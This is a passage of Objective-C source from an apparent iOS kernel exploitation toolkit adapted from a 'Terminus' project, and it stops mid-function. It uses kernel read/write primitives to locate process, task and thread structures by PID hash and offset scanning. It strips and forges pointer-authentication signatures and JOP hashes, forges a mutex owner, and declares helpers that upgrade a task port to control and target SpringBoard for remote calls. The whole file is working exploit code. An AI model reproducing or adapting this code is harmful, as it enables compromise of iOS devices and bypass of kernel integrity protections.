// Adapted for Eagle from Revealer-team/Terminus PR #15
// (commit ae75bf8d2dc953b8dfd2ffc2cd852a90fe83aeb0, GPL-3.0).
// License and attribution: EagleSources/licenses/LICENSE_Terminus_GPL3.txt,
// EagleSources/licenses/NOTICE_Terminus.md.
#pragma clang diagnostic push
#pragma clang diagnostic ignored "-Wunused-function"
#pragma clang diagnostic ignored "-Wunused-label"
#pragma clang diagnostic ignored "-Wunused-but-set-variable"
#pragma clang diagnostic ignored "-Wdeprecated-declarations"
#pragma clang diagnostic ignored "-Waddress-of-packed-member"
#pragma clang diagnostic ignored "-Wsign-compare"
#pragma clang diagnostic ignored "-Wcast-of-sel-type"
#import "EagleTerminusDuoRemoteSession.h"
#import "EagleTerminusAtomicRead.h"
#import "EagleNativeRemoteLease.h"

#import "EagleTerminusDuoOffsets.h"

#import <dlfcn.h>
#import <errno.h>
#import <mach/arm/thread_status.h>
#import <mach/mach.h>
#import <mach/mach_port.h>
#import <mach/task_info.h>
#import <mach-o/dyld.h>
#import <objc/runtime.h>
#import <pthread.h>
#import <stdarg.h>
#import <stdatomic.h>
#import <signal.h>
#import <sys/proc.h>
#import <sys/sysctl.h>
#import <sys/ucontext.h>
#import <unistd.h>

/* Deprecated from the public SDK, but still exported by libSystem on the
 * exact target and used here only by the app-owned transition proof. */
extern int getcontext(ucontext_t *);

/* Present in libSystem on iOS, but intentionally omitted from the public SDK. */
extern kern_return_t mach_vm_allocate(vm_map_t, mach_vm_address_t *,
                                      mach_vm_size_t, int);
extern kern_return_t mach_vm_deallocate(vm_map_t, mach_vm_address_t,
                                        mach_vm_size_t);
extern kern_return_t mach_vm_write(vm_map_t, mach_vm_address_t, vm_offset_t,
                                   mach_msg_type_number_t);
extern kern_return_t mach_vm_read_overwrite(vm_map_t, mach_vm_address_t,
                                            mach_vm_size_t,
                                            mach_vm_address_t,
                                            mach_vm_size_t *);

/* libproc is present on iOS, but its public declarations are omitted from
 * the iPhoneOS SDK.  Keep the ABI-sized subset used to reject a retained
 * zombie PID before any post-delivery kernel write. */
enum {
    RCProcPIDTBSDInfo = 3,
    RCProcFlagInExit = 4,
};
typedef struct {
    uint32_t flags;
    uint32_t status;
    uint32_t xstatus;
    uint32_t pid;
    uint32_t ppid;
    uid_t uid;
    gid_t gid;
    uid_t ruid;
    gid_t rgid;
    uid_t svuid;
    gid_t svgid;
    uint32_t reserved;
    char command[16];
    char name[32];
    uint32_t nfiles;
    uint32_t pgid;
    uint32_t pjobc;
    uint32_t tdev;
    uint32_t tpgid;
    int32_t nice;
    uint64_t startSeconds;
    uint64_t startMicroseconds;
} RCDuoProcBSDInfo;
_Static_assert(sizeof(RCDuoProcBSDInfo) == 136,
               "unexpected proc_bsdinfo ABI");
extern int proc_pidinfo(int, int, uint64_t, void *, int);


uint64_t TerminusResolvedAllproc = 0;
uint64_t TerminusResolvedPidHashDescriptor = 0;
uint64_t TerminusResolvedPlatformTaskPolicy = 0;
uint32_t TerminusResolvedProcTaskOffset = 0;
uint32_t TerminusResolvedThreadTROOffset = 0;
uint32_t TerminusResolvedThreadROTaskOffset = 0;

static NSString *const KRWDuoRCErrorDomain = @"com.0xjohnny.krw.duo-rc";

static const uint64_t kDuoVAMask = 0x3ffffffffffULL;
static const uint64_t kDuoVASign = 0x20000000000ULL;
static const uint64_t kDuoTagMask = 0x0f00000000000000ULL;
static const uint64_t kDuoUserVAMask = 0x7fffffffffULL;

/* iPhone16,2 / 24A446 keeps the older 0xfffffff... kernel layout whose VA
 * is 39 bits wide (the same layout the 24B156 legacy code documents).  The
 * 0xfffffe... A18/A19 targets use a 42-bit VA.  Canonicalizing with the
 * wrong width turns a ptrauth-signed pointer into a non-kernel value:
 * 0x43b4d965fc689380 -> 39-bit 0xffffffe5fc689380 (valid), 42-bit 0x165fc689380. */
static BOOL RCIsOldKernelVALayout(void) {
    return KRWDuoRemoteCallCurrentTarget() ==
        KRWDuoRemoteCallTarget24A446H18Phone16;
}
static uint64_t RCVAMask(void) {
    return RCIsOldKernelVALayout() ? 0x7fffffffffULL : kDuoVAMask;
}
static uint64_t RCVASign(void) {
    return RCIsOldKernelVALayout() ? 0x4000000000ULL : kDuoVASign;
}

enum {
    RCASTGuard = 0x1000,
    RCOSReasonGuard = 23,
    RCThreadInMachException = 0x8000,
    RCArmMachineThreadDisableUserJOP = 0x1,
    RCArmThreadState64NoPtrauth = 0x1,
    RCArmThreadState64IBSignedLR = 0x2,
    RCArmThreadState64KernelSignedPC = 0x4,
    RCArmThreadState64KernelSignedLR = 0x8,
};

/* Exact 24A94425 stack layout for Cyanide's blocked TRO helper. */
static const uint64_t kDuoTROStackSlotFromKernelSP = 0x128;
static const uint64_t kDuoTROMaskFromKernelSP = 0x138;

typedef struct {
    uint64_t x[29];
    uint64_t fp;
    uint64_t lr;
    uint64_t sp;
    uint64_t pc;
    uint32_t cpsr;
    uint32_t flags;
} RCDuoThreadState;

typedef struct {
    mach_msg_header_t head;
    uint64_t ndr;
    uint32_t exception;
    uint32_t codeCount;
    uint64_t code[2];
    uint32_t flavor;
    uint32_t oldStateCount;
    RCDuoThreadState state;
    uint64_t padding[2];
} RCDuoExceptionMessage;

typedef struct __attribute__((packed)) {
    mach_msg_header_t head;
    uint64_t ndr;
    uint32_t retCode;
    uint32_t flavor;
    uint32_t newStateCount;
    RCDuoThreadState state;
} RCDuoExceptionReply;

typedef struct __attribute__((packed)) {
    mach_msg_header_t head;
    mach_msg_body_t body;
    mach_msg_port_descriptor_t thread;
    mach_msg_port_descriptor_t task;
    uint64_t ndr;
    uint32_t exception;
    uint32_t codeCount;
    uint64_t code[2];
    uint64_t padding[2];
} RCDuoDefaultExceptionMessage;

typedef struct __attribute__((packed)) {
    mach_msg_header_t head;
    uint64_t ndr;
    uint32_t retCode;
} RCDuoDefaultExceptionReply;

typedef struct __attribute__((packed)) {
    mach_msg_header_t head;
    mach_msg_body_t body;
    mach_msg_port_descriptor_t port;
    uint64_t cookie;
} RCDuoKmsgPortProbeMessage;

/* Internal ARM_SAVED_STATE64 layout consumed by machine_thread_set_state.
 * Keep its authenticated header qword and trailing word intact; only the
 * public register fields are translated into this snapshot. */
typedef struct {
    uint32_t flavor;
    uint32_t reserved;
    uint64_t x[29];
    uint64_t fp;
    uint64_t lr;
    uint64_t sp;
    uint64_t pc;
    uint32_t cpsr;
    uint32_t trailing;
    uint64_t far;
    uint64_t esr;
    uint64_t jophash;
} RCDuoSavedState64;

typedef struct {
    uint32_t flavor;
    uint32_t reserved;
    uint64_t x0;
} RCDuoSavedStateHead;

typedef struct {
    uint64_t x28;
    uint64_t fp;
    uint64_t lr;
    uint64_t sp;
    uint64_t pc;
    uint32_t cpsr;
    uint32_t trailing;
} RCDuoSavedStateTail;

_Static_assert(sizeof(RCDuoThreadState) == 0x110,
               "unexpected ARM_THREAD_STATE64 layout");
_Static_assert(sizeof(RCDuoExceptionMessage) == 0x160,
               "unexpected exception message layout");
_Static_assert(sizeof(RCDuoExceptionReply) == 0x13c,
               "unexpected exception reply layout");
_Static_assert(offsetof(RCDuoDefaultExceptionMessage, code) == 0x44,
               "unexpected mach_exception_raise request layout");
_Static_assert(sizeof(RCDuoDefaultExceptionMessage) == 0x64,
               "unexpected mach_exception_raise request size");
_Static_assert(sizeof(RCDuoDefaultExceptionReply) == 0x24,
               "unexpected mach_exception_raise reply size");
_Static_assert(offsetof(RCDuoSavedState64, x) == 0x8 &&
               offsetof(RCDuoSavedState64, lr) == 0xf8 &&
               offsetof(RCDuoSavedState64, pc) == 0x108 &&
               offsetof(RCDuoSavedState64, cpsr) == 0x110 &&
               offsetof(RCDuoSavedState64, jophash) == 0x128 &&
               sizeof(RCDuoSavedState64) == 0x130,
               "unexpected ARM_SAVED_STATE64 layout");
_Static_assert(sizeof(RCDuoSavedStateHead) == 0x10 &&
               sizeof(RCDuoSavedStateTail) == 0x30,
               "unexpected sparse ARM_SAVED_STATE64 layout");

static _Atomic int gRCDuoHelperExited;
static _Atomic int gRCDuoSetcontextProbeStage;
static ucontext_t gRCDuoSetcontextProbeContext;
static _Atomic int gRCDuoHelperResult;
static RCDuoWorkerIO *gRCDuoWorkerIO;
static BOOL gRCDuoWorkerIOQuarantined;
enum { RCDuoRetainedExceptionPortCapacity = 2 };
static mach_port_t
    gRCDuoRetainedExceptionPorts[RCDuoRetainedExceptionPortCapacity];

static void RCLog(krw_log_block_t logger, NSString *format, ...);
static NSError *RCError(NSInteger code, NSString *message);
static uint64_t RCLocalXPACD(uint64_t value);
static uint64_t RCLocalPACDA(uint64_t value, uint64_t modifier);
static BOOL RCUpgradeTaskPortToControl(
    uint64_t selfTask, uint64_t targetTask, mach_port_t targetName,
    uint64_t *wordAddressOut, uint64_t *originalWordOut,
    BOOL *mutatedOut, krw_log_block_t logger, NSError **error);
static BOOL RCValidateSpringBoardTaskPort(
    mach_port_t taskPort, pid_t expectedPID, BOOL requireRemoteMemory,
    krw_log_block_t logger, NSError **error);

static BOOL RCHasRetainedExceptionPortCapacity(void) {
    for (size_t index = 0;
         index < RCDuoRetainedExceptionPortCapacity; ++index) {
        if (!MACH_PORT_VALID(gRCDuoRetainedExceptionPorts[index]))
            return YES;
    }
    return NO;
}

static BOOL RCRetainExceptionPort(mach_port_t port) {
    if (!MACH_PORT_VALID(port)) return NO;
    for (size_t index = 0;
         index < RCDuoRetainedExceptionPortCapacity; ++index) {
        if (!MACH_PORT_VALID(gRCDuoRetainedExceptionPorts[index])) {
            gRCDuoRetainedExceptionPorts[index] = port;
            return YES;
        }
    }
    return NO;
}

/*
 * The forged mutex owner must also be the thread that performs the real
 * lock/unlock wake.  On 24A94425 lck_mtx_lock_slow only carries the waiter
 * bit into the acquired lock when the current thread matches the turnstile
 * inheritor.  A different caller can therefore clear an ownerless lock
 * without waking the parked TRO helper.
 *
 * Keep this thread entirely in userspace between publishing its port and the
 * controller's wake command.  In particular, the controller thread remains
 * free to block receiving the autonomous worker result without creating the
 * run-64 turnstile cycle.
 */
typedef struct {
    _Atomic int phase;
    _Atomic uint32_t threadPort;
    _Atomic int result;
    mach_port_t dummyThread;
    mach_port_t exceptionPort;
} RCDuoMutexWakeContext;

enum {
    RCDuoMutexWakeStarting = 0,
    RCDuoMutexWakeReady = 1,
    RCDuoMutexWakeRun = 2,
    RCDuoMutexWakeDone = 3,
    RCDuoMutexWakeCancel = 4,
    RCDuoMutexWakeCancelled = 5,
};

typedef struct {
    uint64_t savedState;
    uint64_t pc;
    uint64_t cpsr;
    uint64_t lr;
    uint64_t x16;
    uint64_t x17;
} RCDuoJOPHashInputs;

typedef struct {
    _Atomic int phase;
    _Atomic uint32_t threadPort;
    _Atomic uint64_t first;
    _Atomic uint64_t firstModifier;
    _Atomic uint64_t second;
    _Atomic uint64_t secondModifier;
    _Atomic uint64_t signedFirst;
    _Atomic uint64_t signedSecond;
    BOOL computeJOPHashes;
    RCDuoJOPHashInputs originalHashInputs;
    RCDuoJOPHashInputs redirectedHashInputs;
    uint64_t originalJOPHash;
    uint64_t redirectedJOPHash;
} RCDuoCoopPACContext;

typedef struct {
    mach_port_t thread;
    mach_port_t exceptionPort;
    void *stack;
    RCDuoCoopPACContext *cooperative;
    uint64_t kernelThread;
    uint64_t originalOptions;
    volatile uint64_t signedValues[2];
    BOOL expectDifferent;
    BOOL cooperativeCreated;
    BOOL optionsMarked;
    BOOL resumed;
    uint32_t localSharedCacheSlide;
    uint32_t targetSharedCacheSlide;
} RCDuoPACSigner;

static void RCInitializePACSigner(RCDuoPACSigner *signer);
static void RCDestroyPACSigner(RCDuoPACSigner *signer);
static BOOL RCPreparePACSigner(uint64_t selfTask,
                               uint64_t ropKey, uint64_t jopKey,
                               RCDuoPACSigner *signer, NSError **error);
static BOOL RCExecutePACSigner(RCDuoPACSigner *signer,
                               uint64_t first, uint64_t firstModifier,
                               uint64_t second, uint64_t secondModifier,
                               uint64_t *signedFirst,
                               uint64_t *signedSecond,
                               NSError **error);
static BOOL RCComputePACAndJOPHashes(
    RCDuoPACSigner *signer,
    uint64_t first, uint64_t firstModifier,
    uint64_t second, uint64_t secondModifier,
    const RCDuoJOPHashInputs *originalHashInputs,
    const RCDuoJOPHashInputs *redirectedHashInputs,
    uint64_t *signedFirst, uint64_t *signedSecond,
    uint64_t *originalJOPHash, uint64_t *redirectedJOPHash,
    NSError **error);

static void RCDuoHelperExitTrampoline(void *rawResult) {
    atomic_store_explicit(&gRCDuoHelperResult, (int)(uintptr_t)rawResult,
                          memory_order_relaxed);
    atomic_store_explicit(&gRCDuoHelperExited, 1, memory_order_release);
    pthread_exit(rawResult);
}

static void *RCDuoMutexWakeThread(void *rawContext) {
    RCDuoMutexWakeContext *context = rawContext;
    atomic_store_explicit(&context->threadPort, mach_thread_self(),
                          memory_order_relaxed);
    int starting = RCDuoMutexWakeStarting;
    if (!atomic_compare_exchange_strong_explicit(
            &context->phase, &starting, RCDuoMutexWakeReady,
            memory_order_release, memory_order_acquire)) {
        atomic_store_explicit(&context->result, KERN_ABORTED,
                              memory_order_relaxed);
        atomic_store_explicit(&context->phase, RCDuoMutexWakeCancelled,
                              memory_order_release);
        return NULL;
    }
    int phase = RCDuoMutexWakeReady;
    while (phase == RCDuoMutexWakeReady) {
        __asm__ volatile("yield");
        phase = atomic_load_explicit(&context->phase, memory_order_acquire);
    }
    if (phase == RCDuoMutexWakeRun) {
        kern_return_t kr = thread_set_exception_ports(
            context->dummyThread, 0, context->exceptionPort,
            EXCEPTION_STATE | MACH_EXCEPTION_CODES, ARM_THREAD_STATE64);
        atomic_store_explicit(&context->result, kr, memory_order_relaxed);
        atomic_store_explicit(&context->phase, RCDuoMutexWakeDone,
                              memory_order_release);
    } else {
        atomic_store_explicit(&context->result, KERN_ABORTED,
                              memory_order_relaxed);
        atomic_store_explicit(&context->phase, RCDuoMutexWakeCancelled,
                              memory_order_release);
    }
    return NULL;
}

static BOOL RCDuoIssueMutexWake(RCDuoMutexWakeContext *context,
                                BOOL *wakeThreadReleased,
                                krw_log_block_t logger, NSError **error) {
    if (!context ||
        atomic_load_explicit(&context->phase, memory_order_acquire) !=
            RCDuoMutexWakeReady) {
        if (error && !*error)
            *error = RCError(54, @"dedicated mutex wake thread was not ready");
        return NO;
    }
    RCLog(logger, @"RC DUO IO phase=mutex-wake state=begin owner=dedicated-thread");
    atomic_store_explicit(&context->phase, RCDuoMutexWakeRun,
                          memory_order_release);
    for (unsigned tick = 0; tick < 500; ++tick) {
        if (atomic_load_explicit(&context->phase, memory_order_acquire) ==
            RCDuoMutexWakeDone) break;
        usleep(10000);
    }
    int phase = atomic_load_explicit(&context->phase, memory_order_acquire);
    int kr = atomic_load_explicit(&context->result, memory_order_relaxed);
    BOOL released = phase == RCDuoMutexWakeDone;
    if (wakeThreadReleased) *wakeThreadReleased = released;
    RCLog(logger,
        @"RC DUO IO phase=mutex-wake state=done result=0x%x released=%d",
        kr, released);
    if (!released || kr != KERN_SUCCESS) {
        if (error && !*error) *error = RCError(54, [NSString stringWithFormat:
            @"dedicated dummy mutex wake failed: released=%d result=0x%x",
            released, kr]);
        return NO;
    }
    return YES;
}

BOOL krw_duo_remotecall_milestone_is_supported(void) {
    return KRWDuoRemoteCallOffsetsForCurrentTarget() != NULL;
}

static void RCLog(krw_log_block_t logger, NSString *format, ...) {
    va_list args;
    va_start(args, format);
    NSString *line = [[NSString alloc] initWithFormat:format arguments:args];
    va_end(args);
    fprintf(stderr, "%s\n", line.UTF8String ?: "RC DUO log encoding failed");
    if (logger) logger(line);
}

static NSError *RCError(NSInteger code, NSString *message) {
    return [NSError errorWithDomain:KRWDuoRCErrorDomain code:code
                            userInfo:@{NSLocalizedDescriptionKey: message}];
}

static BOOL RCReadPortEntry(uint64_t task, mach_port_t name,
                            uint64_t *entryOut, uint64_t *rawPortOut,
                            NSError **error);

BOOL krw_duo_attach_worker_io(RCDuoWorkerIO *io, NSError **error) {
    if (!io || io->fd < 0 || !krw_is_ready() ||
        !krw_duo_remotecall_milestone_is_supported()) {
        if (error) *error = RCError(69, @"worker I/O is not connected");
        return NO;
    }
    KRWInfo info = krw_info();
    if (io->slide != info.kernelSlide || io->base != info.kernelBase ||
        gRCDuoWorkerIO != NULL) {
        if (error) *error = RCError(70,
            @"worker I/O boot identity mismatched or already attached");
        return NO;
    }
    gRCDuoWorkerIO = io;
    return YES;
}

void krw_duo_detach_worker_io(void) {
    gRCDuoWorkerIO = NULL;
}

BOOL krw_duo_worker_io_quarantined(void) {
    return gRCDuoWorkerIOQuarantined;
}

static BOOL RCRead(uint64_t address, void *value, size_t size,
                   NSError **error, NSString *label) {
    if (gRCDuoWorkerIO && gRCDuoWorkerIO->fd >= 0) {
        NSError *workerError = nil;
        if (RCDuoWorkerIORead(gRCDuoWorkerIO, address, value, size,
                              &workerError)) return YES;
        if (error) *error = RCError(71, [NSString stringWithFormat:
            @"%@ worker read at 0x%016llx failed: %@", label, address,
            workerError.localizedDescription ?: @"unknown"]);
        return NO;
    }
    int status = krw_kreadbuf(address, value, size);
    if (status == KRWStatusOK) return YES;
    if (error) {
        *error = RCError(status, [NSString stringWithFormat:
            @"%@ read at 0x%016llx failed: %@", label, address,
            krw_last_error().length ? krw_last_error() : @"unknown error"]);
    }
    return NO;
}

static BOOL RCRead64(uint64_t address, uint64_t *value,
                     NSError **error, NSString *label) {
    return RCRead(address, value, sizeof(*value), error, label);
}

static BOOL RCRead32(uint64_t address, uint32_t *value,
                     NSError **error, NSString *label) {
    return RCRead(address, value, sizeof(*value), error, label);
}

static BOOL RCReadSessionBegin(NSError **error, NSString *label) {
    if (gRCDuoWorkerIO && gRCDuoWorkerIO->fd >= 0) {
        NSError *workerError = nil;
        if (RCDuoWorkerIOReadSessionBegin(gRCDuoWorkerIO,
                                          &workerError)) return YES;
        if (error) *error = RCError(71, [NSString stringWithFormat:
            @"%@ worker read-session begin failed: %@", label,
            workerError.localizedDescription ?: @"unknown"]);
        return NO;
    }
    int status = krw_kread_bulk_session_begin();
    if (status == KRWStatusOK) return YES;
    if (error) *error = RCError(status, [NSString stringWithFormat:
        @"%@ read-session begin failed: %@", label,
        krw_last_error().length ? krw_last_error() : @"unknown error"]);
    return NO;
}

static BOOL RCReadSessionEnd(NSError **error, NSString *label) {
    if (gRCDuoWorkerIO && gRCDuoWorkerIO->fd >= 0) {
        NSError *workerError = nil;
        if (RCDuoWorkerIOReadSessionEnd(gRCDuoWorkerIO,
                                        &workerError)) return YES;
        if (error) *error = RCError(71, [NSString stringWithFormat:
            @"%@ worker read-session end failed: %@", label,
            workerError.localizedDescription ?: @"unknown"]);
        return NO;
    }
    int status = krw_kread_bulk_session_end();
    if (status == KRWStatusOK) return YES;
    if (error) *error = RCError(status, [NSString stringWithFormat:
        @"%@ read-session end failed: %@", label,
        krw_last_error().length ? krw_last_error() : @"unknown error"]);
    return NO;
}

static BOOL RCWrite64(uint64_t address, uint64_t value,
                      NSError **error, NSString *label) {
    if (gRCDuoWorkerIO && gRCDuoWorkerIO->fd >= 0) {
        NSError *workerError = nil;
        if (RCDuoWorkerIOWrite64(gRCDuoWorkerIO, address, value,
                                 &workerError)) return YES;
        if (error) *error = RCError(72, [NSString stringWithFormat:
            @"%@ worker write at 0x%016llx failed: %@", label, address,
            workerError.localizedDescription ?: @"unknown"]);
        return NO;
    }
    int status = krw_kwrite64_observed(address, value);
    if (status == KRWStatusNotReady)
        status = krw_kwrite64_exact(address, value);
    if (status == KRWStatusOK) return YES;
    if (error) {
        *error = RCError(status, [NSString stringWithFormat:
            @"%@ write at 0x%016llx failed: %@", label, address,
            krw_last_error().length ? krw_last_error() : @"unknown error"]);
    }
    return NO;
}

static BOOL RCWriteMonotonicMax64(uint64_t address, uint64_t value,
                                  NSError **error, NSString *label) {
    if (gRCDuoWorkerIO && gRCDuoWorkerIO->fd >= 0) {
        NSError *workerError = nil;
        if (RCDuoWorkerIOMax64(gRCDuoWorkerIO, address, value,
                               &workerError)) return YES;
        if (error) *error = RCError(73, [NSString stringWithFormat:
            @"%@ worker max write at 0x%016llx failed: %@", label, address,
            workerError.localizedDescription ?: @"unknown"]);
        return NO;
    }
    int status = krw_kmax64(address, value);
    if (status == KRWStatusOK) return YES;
    if (error) {
        *error = RCError(status, [NSString stringWithFormat:
            @"%@ write at 0x%016llx failed: %@", label, address,
            krw_last_error().length ? krw_last_error() : @"unknown error"]);
    }
    return NO;
}

static BOOL RCQuiesceTransport(uint32_t timeoutMs, krw_log_block_t logger,
                               NSError **error, NSString *phase) {
    RCLog(logger,
          @"RC DUO IO phase=transport-quiesce state=begin label=%@ timeout_ms=%u",
          phase, timeoutMs);
    NSError *workerError = nil;
    int status = gRCDuoWorkerIO && gRCDuoWorkerIO->fd >= 0 ?
        (RCDuoWorkerIOQuiesce(gRCDuoWorkerIO, &workerError) ?
            KRWStatusOK : KRWStatusPrimitiveFailed) :
        krw_transport_quiesce(timeoutMs);
    if (status != KRWStatusOK) {
        if (error) {
            *error = RCError(status, [NSString stringWithFormat:
                @"transport quiesce %@ failed: %@", phase,
                workerError.localizedDescription ?:
                    (krw_last_error().length ? krw_last_error() :
                        @"unknown error")]);
        }
        RCLog(logger,
              @"RC DUO IO phase=transport-quiesce state=failed label=%@ error=%@",
              phase, krw_last_error().length ? krw_last_error() : @"unknown");
        return NO;
    }
    RCLog(logger,
          @"RC DUO IO phase=transport-quiesce state=done label=%@",
          phase);
    return YES;
}

static uint64_t RCCanonicalize(uint64_t value) {
    uint64_t mask = RCVAMask();
    value &= mask;
    if (value & RCVASign()) value |= ~mask;
    return value;
}

static BOOL RCIsKernelPointer(uint64_t value) {
    uint64_t normalized = value | kDuoTagMask;
    return value != 0 &&
        (normalized & 0xfffffc0000000000ULL) == 0xfffffc0000000000ULL &&
        (value & RCVASign()) != 0;
}

static uint64_t RCPointerForAccess(uint64_t raw) {
    if (!raw) return 0;
    /* Always strip the ptrauth/tag bits before the value is used as an
     * address.  The old tag-tolerant RCIsKernelPointer let signed pointers
     * such as 0xf0fffe019eff4580 through unchanged, and the following krw
     * read then faulted at that signed address. */
    uint64_t canonical = RCCanonicalize(raw);
    if (!RCIsKernelPointer(canonical)) return 0;
    return canonical;
}

BOOL RCDuoWorkerIsKernelPointer(uint64_t value) {
    return RCIsKernelPointer(value);
}

uint64_t RCDuoWorkerCanonicalizePointer(uint64_t raw) {
    return RCPointerForAccess(raw);
}

static uint64_t RCDecodeSMRPointer(uint64_t raw) {
    uint64_t mask = RCVAMask();
    uint64_t sign = RCVASign();
    uint64_t value = raw & mask;
    if ((value & sign) == 0) {
        if (!value) return 0;
        value = (value & ~0x3fffULL & ~sign) | sign;
    } else {
        value &= ~0x1fULL;
    }
    uint64_t canonical = RCCanonicalize(value);
    return canonical;
}

static BOOL RCReadPointer(uint64_t address, uint64_t *value,
                          NSError **error, NSString *label) {
    uint64_t raw = 0;
    if (!RCRead64(address, &raw, error, label)) return NO;
    uint64_t resolved = RCPointerForAccess(raw);
    if (!RCIsKernelPointer(resolved)) {
        if (error) *error = RCError(20, [NSString stringWithFormat:
            @"%@ contained invalid pointer 0x%016llx", label, raw]);
        return NO;
    }
    *value = resolved;
    return YES;
}

static uint32_t RCPIDHash(uint32_t pid) {
    pid ^= pid >> 16;
    pid *= UINT32_C(0x7feb352d);
    pid ^= pid >> 15;
    pid *= UINT32_C(0x846ca68b);
    pid ^= pid >> 16;
    return pid;
}

static krw_log_block_t gRCProcFindLogger;

/*
 * iPhone16,2 / 24A446 does not store the task pointer directly in struct
 * proc.  It follows the xnu-8792/modern layout: p_proc_ro at 0x18, and
 * proc_ro->pr_task at +0x8.  proc and task are adjacent allocations, so the
 * difference is proc_struct_size and can be reused as the direct
 * proc + proc_task form the rest of the RemoteCall code uses.
 */
static void RCDeriveProcTaskOffset(uint64_t proc) {
    if (KRWDuoRemoteCallCurrentTarget() !=
            KRWDuoRemoteCallTarget24A446H18Phone16 ||
        TerminusResolvedProcTaskOffset != 0 || !RCIsKernelPointer(proc)) {
        return;
    }
    const KRWDuoRemoteCallOffsets *o = &kKRWDuoRemoteCallOffsetsCurrent;
    uint64_t ro = 0, task = 0;
    NSError *roError = nil;
    if (!RCRead64(proc + o->proc_ro, &ro, &roError, @"proc.p_proc_ro") ||
        !RCIsKernelPointer(ro)) {
        RCLog(gRCProcFindLogger,
              @"RC DUO PROC-FIND proc_task_derive ro_failed proc=0x%016llx ro=0x%016llx err=%@",
              (unsigned long long)proc, (unsigned long long)ro,
              roError.localizedDescription ?: @"?");
        return;
    }
    NSError *taskError = nil;
    if (!RCRead64(ro + 0x8, &task, &taskError, @"proc_ro.pr_task") ||
        !RCIsKernelPointer(task) || task <= proc || task - proc > 0x10000) {
        RCLog(gRCProcFindLogger,
              @"RC DUO PROC-FIND proc_task_derive task_failed proc=0x%016llx ro=0x%016llx task=0x%016llx err=%@",
              (unsigned long long)proc, (unsigned long long)ro,
              (unsigned long long)task,
              taskError.localizedDescription ?: @"?");
        return;
    }
    TerminusResolvedProcTaskOffset = (uint32_t)(task - proc);
    (void)KRWDuoRemoteCallOffsetsForCurrentTarget();
    RCLog(gRCProcFindLogger,
          @"RC DUO PROC-FIND proc_task_offset=0x%x proc=0x%016llx ro=0x%016llx task=0x%016llx",
          TerminusResolvedProcTaskOffset, (unsigned long long)proc,
          (unsigned long long)ro, (unsigned long long)task);
}

/*
 * iPhone16,2 / 24A446 thread layout differs from the 24A94425 table in the
 * thread_t_tro slot: 0x428 reads 0x07000000, while 0x420 is a queue pointer.
 * Discover it from the live thread: a candidate qword is thread_ro when it
 * canonicalizes to a kernel pointer and that structure's tro_owner (+0)
 * equals the thread.  Only a small window is scanned to keep KRW exposure short.
 */
static void RCDiscoverThreadTRO(uint64_t thread, uint64_t task) {
    if (!RCIsKernelPointer(thread)) return;
    const KRWDuoRemoteCallOffsets *o = &kKRWDuoRemoteCallOffsetsCurrent;
    for (uint32_t off = 0x300; off < 0x600; off += 8) {
        uint64_t raw = 0;
        NSError *scanError = nil;
        if (!RCRead64(thread + off, &raw, &scanError,
                      @"thread tro scan")) continue;
        uint64_t tro = RCPointerForAccess(raw);
        if (!RCIsKernelPointer(tro)) continue;
        uint64_t owner = 0;
        NSError *ownerError = nil;
        if (!RCRead64(tro, &owner, &ownerError,
                      @"thread tro owner scan")) continue;
        if (owner != thread) continue;
        /* owner==thread alone also matches the task->threads queue head;
         * thread_ro->tro_task must also point back at this task. */
        uint64_t troTask = 0;
        NSError *taskError = nil;
        if (!RCRead64(tro + o->thread_ro_task, &troTask, &taskError,
                      @"thread tro task scan")) continue;
        RCLog(gRCProcFindLogger,
              @"RC DUO THREADS tro_candidate off=0x%x tro=0x%016llx task=0x%016llx",
              off, (unsigned long long)tro, (unsigned long long)troTask);
        if (troTask != task) continue;
        TerminusResolvedThreadTROOffset = off;
        (void)KRWDuoRemoteCallOffsetsForCurrentTarget();
        RCLog(gRCProcFindLogger,
              @"RC DUO THREADS tro_offset=0x%x thread=0x%016llx tro=0x%016llx",
              off, (unsigned long long)thread, (unsigned long long)tro);
        return;
    }
    RCLog(gRCProcFindLogger,
          @"RC DUO THREADS tro_offset_not_found thread=0x%016llx",
          (unsigned long long)thread);
}

static void RCDiscoverThreadROTaskOffset(uint64_t tro, uint64_t task) {
    if (!RCIsKernelPointer(tro)) return;
    for (uint32_t off = 0x10; off <= 0x40; off += 8) {
        uint64_t v = 0;
        NSError *e = nil;
        if (!RCRead64(tro + off, &v, &e, @"thread_ro task scan")) continue;
        RCLog(gRCProcFindLogger,
              @"RC DUO THREADS tro_field off=0x%x value=0x%016llx",
              off, (unsigned long long)v);
        if (v == task) {
            TerminusResolvedThreadROTaskOffset = off;
            (void)KRWDuoRemoteCallOffsetsForCurrentTarget();
            RCLog(gRCProcFindLogger,
                  @"RC DUO THREADS tro_task_offset=0x%x tro=0x%016llx task=0x%016llx",
                  off, (unsigned long long)tro, (unsigned long long)task);
            return;
        }
    }
    RCLog(gRCProcFindLogger,
          @"RC DUO THREADS tro_task_offset_not_found tro=0x%016llx task=0x%016llx",
          (unsigned long long)tro, (unsigned long long)task);
}

static BOOL RCResolveProcByPID(pid_t wanted, uint64_t slide,
                               uint64_t *procOut, NSError **error) {
    const KRWDuoRemoteCallOffsets *o = &kKRWDuoRemoteCallOffsetsCurrent;
    /* 24A446 pid hash path: the exact kernelcache hashes p_pid at
     * proc+0x60 with the same 0x7feb352d/0x846ca68b mixer, reads the
     * smr_hash descriptor at 0xb3a4208, and links buckets through
     * proc+0xa0 (so the smrq_slink is p_hash at +0xa0).  The allproc
     * guesstimate stays as a fallback only. */
    static uint64_t cachedSlide;
    static uint64_t cachedDescriptor;
    uint64_t descriptor = 0;
    if (cachedSlide == slide && cachedDescriptor != 0) {
        descriptor = cachedDescriptor;
    } else {
        if (!RCRead64(o->pid_hash_descriptor + slide, &descriptor, error,
                      @"PID hash descriptor")) return NO;
        cachedDescriptor = descriptor;
        cachedSlide = slide;
    }

    unsigned shift = (unsigned)((descriptor >> 48) & 0x3f);
    if (shift < 32 || shift > 63) {
        if (error) *error = RCError(21, @"invalid PID hash shift");
        return NO;
    }
    uint64_t mask = UINT64_MAX >> shift;
    if (mask < 7 || mask > UINT32_MAX || (mask & (mask + 1)) != 0) {
        if (error) *error = RCError(22, @"invalid PID hash mask");
        return NO;
    }
    uint64_t table = descriptor | UINT64_C(0x00ff000000000000);
    uint64_t index = RCPIDHash((uint32_t)wanted) & (uint32_t)mask;
    RCLog(gRCProcFindLogger,
          @"RC DUO PROC-FIND pid_hash0 wanted=%d desc=0x%016llx shift=%u mask=0x%llx table=0x%016llx index=0x%llx",
          wanted, (unsigned long long)descriptor, shift,
          (unsigned long long)mask, (unsigned long long)table,
          (unsigned long long)index);
